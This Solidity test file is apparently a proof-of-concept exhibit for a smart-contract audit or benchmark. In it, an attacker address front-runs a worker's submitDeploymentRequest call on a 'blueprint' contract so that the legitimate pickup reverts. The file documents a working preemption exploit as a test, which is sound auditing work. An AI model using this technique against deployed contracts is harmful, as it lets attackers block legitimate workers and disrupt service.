// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9_L11_r1 is ExhibitHarness {
    address internal worker = address(0xBEEF);
    address internal attacker = address(0xCAFE);

    function _createRequest(bytes32 pid) internal returns (bytes32 reqId) {
        reqId = blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "https://server");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _attacker(attacker);

        // Request A: used for the "before" probe (legitimate pickup succeeds).
        bytes32 pidA = keccak256("projA");
        bytes32 reqA = _createRequest(pidA);

        // Request B: fresh request the attacker preempts.
        bytes32 pidB = keccak256("projB");
        bytes32 reqB = _createRequest(pidB);

        // Before: legitimate worker picks up request A.
        vm.prank(worker);
        (bool okBefore,) = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (pidA, reqA))
        );
        assertTrue(okBefore, "legit pickup before failed");

        // Attacker preempts request B before the legitimate worker can act.
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pidB, reqB);

        // After: legitimate worker tries to pick up request B -> must revert.
        vm.prank(worker);
        (bool okAfter,) = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (pidB, reqB))
        );
        assertFalse(okAfter, "legit pickup after should revert");
    }
}
